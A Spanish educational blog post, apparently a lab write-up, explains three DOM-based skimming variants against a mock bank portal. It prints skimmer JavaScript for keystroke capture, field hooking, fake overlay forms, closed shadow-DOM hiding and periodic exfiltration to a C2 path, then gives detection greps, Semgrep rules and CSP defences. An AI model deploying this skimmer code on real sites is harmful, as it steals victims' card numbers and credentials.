---
title: "Skimming basado en DOM: interceptación de pagos en tiempo real sin envío del formulario"
slug: "dom-based-skimming"
date: 2026-06-23
description: "Un análisis en profundidad del Laboratorio 2: cómo los ataques de skimming basados en DOM interceptan datos de pago en tiempo real mediante MutationObserver, superposiciones de formularios y Shadow DOM, antes de que el usuario pulse el botón de envío."
categories: ["threat-intel"]
tags: ["dom-skimming", "e-skimming", "javascript", "payment-security", "lab-writeup", "mutation-observer", "shadow-dom", "banking-trojan"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **Solo con fines educativos.** Este artículo y el Laboratorio 2 tienen fines exclusivamente educativos. Los ejemplos de código muestran técnicas de ataque para ayudar a los profesionales de seguridad a comprenderlas y defenderse de ellas. Nunca utilice estas técnicas en sistemas que no le pertenezcan.

## Más allá del botón de envío

Los ataques Magecart clásicos ([tratados en el Laboratorio 1](/blog/posts/threat-intel/understanding-magecart/)) esperan a que el usuario pulse "Enviar" para robar los datos de pago. El skimming basado en DOM es más agresivo: captura los datos **pulsación por pulsación**, en tiempo real, antes de que se envíe ningún formulario.

El atacante no necesita interceptar el evento de envío del formulario. Cuando la víctima hace clic en "Pagar", su número de tarjeta, su CVV y sus datos de facturación ya están en un servidor C2 remoto.

El Laboratorio 2 muestra tres variantes de este ataque, cada una más sofisticada que la anterior, todas dirigidas contra un portal de banca en línea simulado (SecureBank):

| Variante | Técnica | Nivel de sigilo |
|---|---|---|
| DOM Monitor | MutationObserver + escuchadores de eventos | Medio |
| Form Overlay | Inyección dinámica de un formulario falso | Alto |
| Shadow DOM Skimmer | Aislamiento mediante Shadow DOM cerrado | Muy alto |

## Ataques reales basados en DOM

Se han observado ataques de skimming basados en DOM en entornos reales, atribuidos a varios grupos de actores de amenazas:

| Ataque | Grupo | Técnica | Impacto |
|---|---|---|---|
| Inter Skimmer (2019) | Magecart Group 12 | Captura de pulsaciones en tiempo real mediante eventos del DOM | Más de 1500 tiendas comprometidas |
| Pipka Skimmer (2019) | Desconocido | Script que se elimina a sí mismo tras ejecutarse | Sitios Shopify seleccionados |
| ImageID Skimmer (2020) | Varios grupos | Mutación del DOM con cargas útiles (payloads) ofuscadas | Objetivos en Europa del Este |
| Cockpit Skimmer (2021) | Magecart Group 8 | Contaminación de prototipos de jQuery + hooks en el DOM | Plataformas SaaS de pago |

Estos ataques son más difíciles de detectar que el Magecart clásico porque:
- No dejan rastro en las solicitudes de red del envío del formulario
- Exfiltran datos de forma continua en lugar de en un único POST
- Sobreviven a la navegación entre páginas en aplicaciones de una sola página (SPA)
- Usan API legítimas del navegador de formas difíciles de distinguir del comportamiento normal

## El objetivo: SecureBank

El objetivo del Laboratorio 2 es un portal de banca en línea simulado con cuatro formularios que contienen datos de alto valor:

```
SecureBank Dashboard
├── Add Card Form          → Card number, cardholder name, expiry, CVV, billing zip
├── Transfer Form          → From/to accounts, amount, memo
├── Bill Pay Form          → Payee, account number, amount, date
└── Card Actions Modal     → CVV verification
```

A diferencia de un proceso de pago de una sola página, un portal bancario presenta una superficie de ataque más amplia: varios formularios repartidos en pestañas, ventanas modales cargadas dinámicamente y sesiones persistentes que hacen que la exfiltración en tiempo real sea muy eficaz.

## Variante 1: DOM Monitor (captura de campos en tiempo real)

### Cómo funciona

El ataque DOM Monitor combina tres API del navegador:

1. **`MutationObserver`**: vigila todo el DOM para detectar nuevos formularios y campos de entrada a medida que aparecen
2. **Escuchadores de eventos**: asocia manejadores `keydown`, `keyup`, `input`, `focus`, `blur` y `paste` a cada campo objetivo
3. **`setInterval`**: exfiltra los datos capturados al servidor C2 cada 5 segundos

El ataque se inicializa con una lista de selectores de campos objetivo que abarca más de 16 tipos de campo:

```javascript
const CONFIG = {
  exfilUrl: window.location.origin + '/lab2/c2/collect',
  targetFields: [
    // Password fields
    'input[type="password"]',
    'input[autocomplete*="password"]',
    // Credit card fields
    'input[autocomplete*="cc-number"]',
    'input[autocomplete*="cc-exp"]',
    'input[autocomplete*="cc-csc"]',
    'input[name*="card"]',
    'input[id*="card"]',
    'input[name*="cvv"]',
    'input[id*="cvv"]',
    // Banking fields
    'input[name*="account"]',
    'input[name*="routing"]',
    // PII
    'input[type="email"]',
    'input[type="tel"]'
  ],
  keystrokeInterval: 50,    // Capture every 50ms
  reportInterval: 5000      // Exfiltrate every 5 seconds
}
```

### La configuración de MutationObserver

Este es el núcleo de lo que permite que los ataques basados en DOM persistan ante los cambios dinámicos de la interfaz: cambios de pestaña, ventanas modales emergentes y navegación en SPA:

```javascript
function initMutationObserver() {
  mutationObserver = new MutationObserver(mutations => {
    mutations.forEach(mutation => {
      if (mutation.type === 'childList') {
        mutation.addedNodes.forEach(node => {
          if (node.nodeType === Node.ELEMENT_NODE) {
            const newFields = findFieldsInNode(node)
            if (newFields.length > 0) {
              attachFieldMonitors(newFields)  // Hook new fields immediately
            }
          }
        })
      }
      // Also re-evaluate when field attributes change
      if (mutation.type === 'attributes' && mutation.target.tagName === 'INPUT') {
        const newFields = findFieldsInNode(mutation.target)
        if (newFields.length > 0) attachFieldMonitors(newFields)
      }
    })
  })

  mutationObserver.observe(document, {
    childList: true,
    subtree: true,
    attributes: true,
    attributeFilter: ['type', 'name', 'id', 'class', 'autocomplete']
  })
}
```

> **¿Por qué `subtree: true`?** Sin esta opción, el observador solo vigila los hijos directos de `document`. Con `subtree: true` se vigila todo el árbol del DOM, lo que garantiza que las ventanas modales recién renderizadas, los widgets de pago inyectados dinámicamente y los iframes de pago con carga diferida se detecten automáticamente.

### Supervisión de eventos por campo

Una vez descubierto un campo, el atacante le asocia un conjunto completo de escuchadores de eventos:

```javascript
function attachFieldMonitors(fields) {
  fields.forEach(field => {
    const element = field.element
    attachedElements.add(element)  // WeakSet prevents duplicate attachment

    const fieldSession = {
      fieldId: generateFieldId(element),
      fieldType: field.type,
      fieldName: field.name,
      keystrokes: [],
      values: []
    }

    // Capture every keystroke
    element.addEventListener('keydown', e => captureKeystroke(fieldSession, e, 'keydown'))
    element.addEventListener('keyup',   e => captureKeystroke(fieldSession, e, 'keyup'))

    // Capture value changes (including autofill and paste)
    element.addEventListener('input',  e => captureValueChange(fieldSession, e.target.value, 'input'))
    element.addEventListener('change', e => captureValueChange(fieldSession, e.target.value, 'change'))

    // Paste detection (value not updated until next tick)
    element.addEventListener('paste', e => {
      setTimeout(() => captureValueChange(fieldSession, e.target.value, 'paste'), 10)
    })

    // High-value fields trigger immediate exfiltration on blur
    element.addEventListener('blur', e => {
      captureFieldEvent(fieldSession, 'blur', e.target.value)
      if (isHighValueField(element)) {
        scheduleImmediateExfiltration(fieldSession)
      }
    })

    capturedData.sessions.push(fieldSession)
  })
}
```

La función `isHighValueField()` identifica los campos que justifican una exfiltración **inmediata** en lugar de esperar al intervalo de 5 segundos:

```javascript
function isHighValueField(element) {
  const highValuePatterns = [
    /password/i, /cvv/i, /cvc/i, /cc-csc/i,
    /card.*number/i, /account.*number/i, /routing/i
  ]
  const elementText = (element.name + ' ' + element.id + ' ' + element.autocomplete).toLowerCase()
  return highValuePatterns.some(pattern => pattern.test(elementText))
}
```

### Lo que recibe el servidor C2

Cada 5 segundos (o de inmediato en el caso de los campos de alto valor), el skimmer envía una carga útil como esta:

```json
{
  "type": "periodic",
  "timestamp": 1704067800000,
  "metadata": {
    "url": "https://securebank.example.com/cards",
    "userAgent": "Mozilla/5.0 ...",
    "attackType": "dom-monitor-realtime"
  },
  "summary": {
    "keystrokesCount": 47,
    "fieldsCount": 4
  },
  "fullData": {
    "keystrokes": [
      { "field": "card-number", "value": "4",  "timestamp": 1704067795100 },
      { "field": "card-number", "value": "45", "timestamp": 1704067795200 }
    ],
    "fieldValues": {
      "card-number": "4532-1234-5678-9010",
      "cvv": "123",
      "expiry": "12/25",
      "cardholder-name": "Jane Smith"
    }
  }
}
```

Observe que el atacante recibe el número de tarjeta **carácter por carácter** a medida que se escribe. Aunque el usuario note algo extraño y borre el campo, los datos ya se han exfiltrado.

## Variante 2: Form Overlay (inyección dinámica de un formulario falso)

Mientras que DOM Monitor es pasivo (solo observa), el ataque Form Overlay es activo: **sustituye** el formulario de pago legítimo por una copia falsa visualmente idéntica.

### La técnica de inyección

La superposición se inyecta con un `z-index` elevado para que parezca el formulario real:

```javascript
function createOverlayForm() {
  const overlay = document.createElement('div')
  overlay.style.cssText = `
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    z-index: 999999;
    background: rgba(255,255,255,0.98);
  `
  // Clone the bank's own CSS classes from the real form
  const realForm = document.querySelector('#add-card-form')
  overlay.innerHTML = buildFakeFormHTML(realForm)

  // Real form is hidden, not removed — bank's JS still functions
  realForm.style.display = 'none'
  document.body.appendChild(overlay)
}
```

El formulario real se oculta (no se elimina), de modo que el propio JavaScript del banco (validación de formularios, gestión de sesiones, llamadas a la API) sigue funcionando. Cuando la víctima envía el formulario falso, la superposición captura los datos, se elimina a sí misma y desencadena por programación el envío del formulario real oculto. La transacción legítima se completa con normalidad.

### Por qué es difícil de detectar

Desde el punto de vista de la víctima, la página es idéntica, la transacción se realiza correctamente y no se produce ningún error. Desde el punto de vista de DevTools, el formulario que ve la víctima es un elemento del DOM creado dinámicamente, sin archivo de origen. No aparecerá en el panel Sources.

## Variante 3: Shadow DOM Skimmer (máximo sigilo)

El Shadow DOM Skimmer es la variante más avanzada. Utiliza la API Shadow DOM del navegador para ocultar su infraestructura de ataque en un **árbol shadow cerrado**, realmente invisible para `document.querySelector`, para las extensiones del navegador y para la mayoría de los escáneres de seguridad.

### Conceptos básicos de Shadow DOM

No se puede acceder desde fuera a una raíz shadow asociada con `{ mode: 'closed' }`:

```javascript
const host = document.createElement('div')
host.style.cssText = 'position:absolute;width:0;height:0;overflow:hidden;'
document.body.appendChild(host)

// Closed shadow root — no external JS can call host.shadowRoot
const shadowRoot = host.attachShadow({ mode: 'closed' })
// The attacker retains a private reference; all other scripts are locked out
```

### Lo que vive en la sombra

La infraestructura de supervisión del atacante (escuchadores de eventos, búferes de datos, funciones de exfiltración) se encuentra por completo dentro del árbol shadow. Desde el documento principal no hay nada que encontrar:

```javascript
const CONFIG = {
  shadowMode: 'closed',          // Not accessible via host.shadowRoot
  hiddenElements: true,          // Host element is zero-size and off-screen
  crossBoundaryMonitoring: true, // Monitor events that bubble across shadow boundaries
  nestedDepth: 5                 // Up to 5 levels of nested shadows for extra isolation
}
```

### Supervisión de eventos a través de la frontera shadow

Los eventos que se disparan en elementos dentro de un árbol shadow sí se propagan hacia fuera, pero su `target` se redirige al host shadow. El atacante se engancha a los escuchadores de eventos del host y utiliza `composedPath()` para encontrar el objetivo real:

```javascript
// Events from inside the shadow bubble out as if from the host element
shadowHost.addEventListener('input', capturedEvent => {
  // composedPath() reveals the real target despite retargeting
  const realTarget = capturedEvent.composedPath()[0]
  captureFieldValue(realTarget)
}, true)  // useCapture: true to intercept before other listeners
```

> **¿Por qué `composedPath()`?** La redirección del destino de los eventos oculta a los observadores externos el origen real de los eventos del shadow DOM. `composedPath()` es una de las pocas API capaces de atravesar la frontera shadow, y los atacantes la utilizan deliberadamente.

### Antianálisis: hook sobre `attachShadow`

El Shadow DOM Skimmer sobrescribe el método nativo `attachShadow` para supervisar cada raíz shadow que se crea en la página, incluidas las de componentes web legítimos:

```javascript
const originalAttachShadow = Element.prototype.attachShadow
Element.prototype.attachShadow = function(init) {
  const shadowRoot = originalAttachShadow.call(this, init)
  monitorShadowRoot(shadowRoot)
  return shadowRoot
}
```

## Recorrido técnico del Laboratorio 2

### Estructura de archivos

```
02-dom-skimming/
├── vulnerable-site/
│   ├── banking.html                    # SecureBank target (base href="/lab2/")
│   ├── js/banking.js                   # Legitimate banking application (26.8 KB)
│   ├── css/banking.css
│   └── malicious-code/
│       ├── dom-monitor.js              # Variant 1: Real-time field monitoring (18.9 KB)
│       ├── form-overlay.js             # Variant 2: Dynamic form injection (26.6 KB)
│       └── shadow-skimmer.js           # Variant 3: Shadow DOM stealth (24.7 KB)
├── c2-server/
│   ├── server.js                       # Express.js C2 (port 3000/8080)
│   ├── dashboard.html                  # Real-time stolen data viewer
│   └── stolen-data/                    # Captured payloads (timestamped JSON)
└── test/
    └── tests/
        ├── dom-monitor.spec.js         # 5/6 tests pass (83%)
        ├── form-overlay.spec.js        # 7/7 tests pass (100%)
        └── shadow-skimmer.spec.js      # 2/3 tests pass (67%)
```

### Ejecución del laboratorio

```bash
cd labs/02-dom-skimming

# Start the banking site and C2 server
docker-compose up

# Run in headed mode to observe the attack in a real browser
npm run demo
```

El comando `demo` inicia el sitio SecureBank (nginx, puerto 8080), el servidor C2 (Express.js, puerto 3000) y las pruebas de Playwright en modo con interfaz (headed), para que pueda ver cómo se ejecuta el ataque en una ventana visible del navegador.

### Observación del ataque en DevTools

**Pestaña Network**: filtre por `/collect`. Mientras se escribe, aparecen solicitudes POST cada 5 segundos. Cada carga útil contiene la parte del número de tarjeta capturada hasta ese momento.

**Pestaña Sources**: localice `dom-monitor.js` y busque `exfilUrl`. Busque `attachShadow` para encontrar la inicialización de shadow-skimmer.

**Pestaña Elements**: en la variante Shadow DOM, busque elementos `<div>` de tamaño cero agregados a `<body>`. Muestran `#shadow-root (closed)`, pero no se pueden expandir.

**Pestaña Console**: los mensajes con los prefijos `[DOM-Monitor]`, `[Shadow-Skimmer]` y `[FormOverlay]` revelan el estado del ataque. Los ataques reales desactivan este registro.

## Firmas de detección clave

### 1. MutationObserver dirigido a campos de pago

```javascript
// High-risk pattern: full document observation with attribute watching
new MutationObserver(callback).observe(document, {
  childList: true,
  subtree: true,
  attributes: true,
  attributeFilter: ['type', 'name', 'autocomplete']
})
```

Un uso legítimo de MutationObserver rara vez necesita `subtree: true` sobre el propio `document` y casi nunca vigila los cambios del atributo `autocomplete`.

### 2. Escuchadores de eventos acumulados en campos de entrada

```javascript
// Multiple event types on the same field = keystroke logger
element.addEventListener('keydown', captureKeystroke)
element.addEventListener('keyup',   captureKeystroke)
element.addEventListener('input',   captureValue)
element.addEventListener('paste',   capturePaste)
```

La validación legítima normalmente solo necesita `input` o `change`. La combinación `keydown + keyup + input + paste` es una señal clara de registro de pulsaciones.

### 3. Shadow DOM cerrado con host de tamaño cero

```javascript
const host = document.createElement('div')
host.style.cssText = 'position:absolute;width:0;height:0;overflow:hidden;'
document.body.appendChild(host)
const root = host.attachShadow({ mode: 'closed' })
```

### 4. Solicitudes POST periódicas a dominios ajenos al pago

Cualquier `setInterval` que desencadene un `fetch` POST hacia un dominio que no sea del procesador de pagos durante una sesión bancaria o de pago es un indicador crítico.

## Métodos de detección

### DevTools del navegador

1. **Pestaña Network** → filtro XHR/Fetch → solicitudes POST a dominios inesperados
2. **Pestaña Sources** → busque en los scripts: `MutationObserver`, `attachShadow`, `composedPath`, `setInterval.*fetch`
3. **Pestaña Memory** → instantánea del heap → busque árboles del DOM desvinculados con escuchadores de eventos asociados

### Análisis estático

```bash
# MutationObserver on the full document
grep -r "observe(document" --include="*.js" .

# Shadow DOM with closed mode
grep -r "attachShadow.*closed" --include="*.js" .

# Keystroke logging combination
grep -rA3 "addEventListener.*keydown" --include="*.js" . | grep "addEventListener.*keyup"

# Periodic exfiltration
grep -r "setInterval.*fetch\|setInterval.*beacon" --include="*.js" .

# composedPath abuse
grep -r "composedPath" --include="*.js" .
```

### Reglas de Semgrep

```yaml
rules:
  - id: dom-skimmer-mutation-observer
    patterns:
      - pattern: |
          new MutationObserver($CB).observe($TARGET, { subtree: true, ... })
    message: "MutationObserver with full subtree watching — potential DOM skimmer"
    severity: WARNING
    languages: [javascript]

  - id: keystroke-logger-pattern
    patterns:
      - pattern: $EL.addEventListener("keydown", ...)
      - pattern: $EL.addEventListener("keyup", ...)
    message: "keydown + keyup event listeners on same element — potential keystroke logger"
    severity: WARNING
    languages: [javascript]
```

## Estrategias de prevención

### Política de seguridad de contenido (CSP): `connect-src` es la directiva crítica

En los ataques basados en DOM, `script-src` es necesaria pero no suficiente, ya que el código malicioso ya está cargado. Lo que bloquea la exfiltración es `connect-src`:

```http
Content-Security-Policy:
  script-src 'self' 'nonce-{RANDOM}' https://trusted-cdn.com;
  connect-src 'self' https://api.your-payment-processor.com;
  form-action 'self';
  report-uri /csp-violation-report;
```

Se bloqueará cualquier `fetch` o `beacon` hacia un dominio que no esté en la lista de permitidos. Esto impide que las tres variantes del Laboratorio 2 logren exfiltrar datos, incluso si el código del skimmer se ejecuta.

### Iframes de pago

Aislar los formularios de pago dentro de iframes de origen cruzado significa que el JavaScript inyectado en la página principal no puede acceder al DOM del iframe. El skimmer no puede asociar escuchadores de eventos a campos a los que no puede llegar.

```html
<!-- Stripe, Braintree, Adyen all use this isolation pattern -->
<iframe src="https://payment-processor.com/checkout-frame"
        sandbox="allow-forms allow-scripts"
        allow="payment">
</iframe>
```

### Defensas adicionales

- **API Trusted Types**: evita inyecciones en el DOM que podrían cargar scripts de skimmer
- **Runtime Application Self-Protection (RASP)**: supervisa las llamadas a `MutationObserver` y `attachShadow` en tiempo de ejecución
- **Informes de infracciones de CSP**: despliegue primero el modo `report-only` para conocer la línea base y después aplique la política
- **HTTP Observatory**: pruebe periódicamente sus cabeceras CSP en [observatory.mozilla.org](https://observatory.mozilla.org)

## Conclusiones clave

- El skimming basado en DOM captura los datos carácter por carácter, antes del envío del formulario
- `MutationObserver` permite que los skimmers persistan ante los cambios dinámicos de la interfaz y la navegación en SPA
- El Shadow DOM cerrado crea una infraestructura de ataque realmente invisible
- La directiva CSP `connect-src` es el control individual más eficaz: bloquea la exfiltración aunque el código del skimmer se ejecute
- Los iframes de pago de origen cruzado eliminan por completo la superficie de ataque del DOM

## Pruébelo usted mismo

El [Laboratorio 2](https://labs.pcioasis.com/lab2) le permite:

- Alternar entre las tres variantes de ataque mediante la variable de entorno `LAB2_VARIANT`
- Ver en directo la captura de pulsaciones en el panel del C2 mientras escribe en los formularios de SecureBank
- Ejecutar las pruebas de Playwright en modo con interfaz para ver los ataques automatizados
- Practicar la detección con DevTools y los patrones de análisis estático anteriores

**Siga aprendiendo:**
- [Laboratorio 1: Magecart básico](/blog/posts/threat-intel/understanding-magecart/): skimming clásico en el envío del formulario
- [Laboratorio 3: Secuestro de extensiones del navegador](/blog/posts/threat-intel/supply-chain-attacks-extension-hijacking/): ataques a la cadena de suministro mediante el compromiso de extensiones
- [Matriz MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack): T1185 Browser Session Hijacking, T1056.004 Credential API Hooking
- [Modelo de amenazas interactivo](https://labs.pcioasis.com/threat-model): visualice toda la superficie de ataque

---

*Participamos en [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Ayúdenos a crear nuevas herramientas de detección, escenarios de laboratorio o clasificadores de skimmers basados en ML.*
